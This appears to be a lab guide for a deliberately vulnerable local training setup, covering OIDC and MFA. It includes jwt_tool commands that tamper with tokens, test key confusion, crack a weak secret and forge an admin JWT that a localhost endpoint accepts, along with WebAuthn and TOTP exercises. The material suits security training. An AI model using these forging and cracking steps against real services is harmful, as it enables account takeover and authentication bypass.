# 09 — OIDC & MFA (jwt_tool, OIDF Conformance Suite, python-fido2, oathtool)

Goal: attack OIDC/JWT on the backend and Keycloak, run an OIDC conformance pass,
and exercise MFA (WebAuthn + TOTP).

## jwt_tool (v2.3.0)

1. Capture a token:

```bash
TOKEN=$(curl -s -X POST localhost:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"password"}' | jq -r .token)
```

2. Inspect and attack:

```bash
jwt_tool "$TOKEN"
jwt_tool "$TOKEN" -T                         # tamper tests
jwt_tool "$TOKEN" -X k                       # key-confusion tests
jwt_tool "$TOKEN" -C -d targets/db/wordlist.txt   # crack weak secret
jwt_tool "$TOKEN" -I -pc username -pv admin \
  -S hs256 -p sup3rs3cr3t                               # forge signed token
```

3. Verify the forged token against the live endpoint:

```bash
curl -s localhost:8080/api/profile -H "Authorization: Bearer $FORGED"
```

Expected: `alg:none` accepted, weak secret `sup3rs3cr3t` cracked, and a forged
`admin` token accepted by `/api/profile`.

## OIDF Conformance Suite (self-hosted, release-v5.3.4)

The OpenID Foundation conformance suite tests a provider against the OIDC specs.

1. Start the self-hosted suite with `oidf-conformance-suite up` (see the root
   README for the URL and the `/etc/hosts` entry) and point it at the lab provider.
2. Register the OP with the discovery URL:
   `http://localhost:8081/realms/lab/.well-known/openid-configuration`.
3. Use `api-client` (secret `weak-secret`) or `spa-app` as the test client and run
   the **OIDCC** (certification) and **OIDC-C** (configuration) profiles.

Expected: the suite reports the intentional deviations — wildcard redirects, implicit
flow without PKCE, long token lifetimes — as conformance failures. It doubles as a
defensive checklist: fix those in Keycloak and re-run to see the profile go green.

## python-fido2 (2.2.1) — WebAuthn

The `webauthn-user` (password `password`) is forced through the `webauthn-register`
required action. Inside `nix develop`, `python3` already has fido2 2.2.1 installed;
`python-fido2` is a thin wrapper around that interpreter. Use a Python script
(fido2 library) to act as the authenticator:

1. Start a browser login as `webauthn-user`, or script the Keycloak auth flow to
   reach the WebAuthn registration challenge.
2. Extract the `PublicKeyCredentialCreationOptions` (challenge, rp, user, pubKeyCredParams).
3. With python-fido2, create a virtual authenticator and sign the attestation:

```python
from fido2 import cbor
from fido2.server import Fido2Server
from fido2.webauthn import PublicKeyCredentialCreationOptions
# decode the options, generate an ES256 key pair, build the attestation response,
# then POST it back to Keycloak's registration endpoint
```

4. After registration, complete a login and use the same virtual authenticator to
   sign the `PublicKeyCredentialRequestOptions` assertion.

Expected: a working WebAuthn register→authenticate loop against Keycloak, and an
understanding of where a phishing/MITM could inject a malicious `rpId` or bypass
`userVerification`.

## oathtool (2.6.15) — TOTP

The `mfa-user` (password `password`) is forced through `CONFIGURE_TOTP`.

1. Log in as `mfa-user` at
   `http://localhost:8081/realms/lab/account` and reach the TOTP setup page.
2. Extract the `otpauth://` URI / base32 secret (use Burp to see the secret in the
   setup response if it's exposed, or decode the QR).
3. Generate codes with oathtool and verify they match the authenticator:

```bash
oathtool --totp -b "JBSWY3DPEHPK3PXP"          # current 6-digit code
oathtool --totp -b --verbose "JBSWY3DPEHPK3PXP" # show counter/period details
```

4. Finish the setup by submitting the oathtool-generated code, then log in again
   and generate the next code to satisfy the MFA challenge.

Expected: a working TOTP setup/login loop, and practice at the mechanics of
time-based OTP (30s period, base32 secret) that OIDC MFA testing relies on.
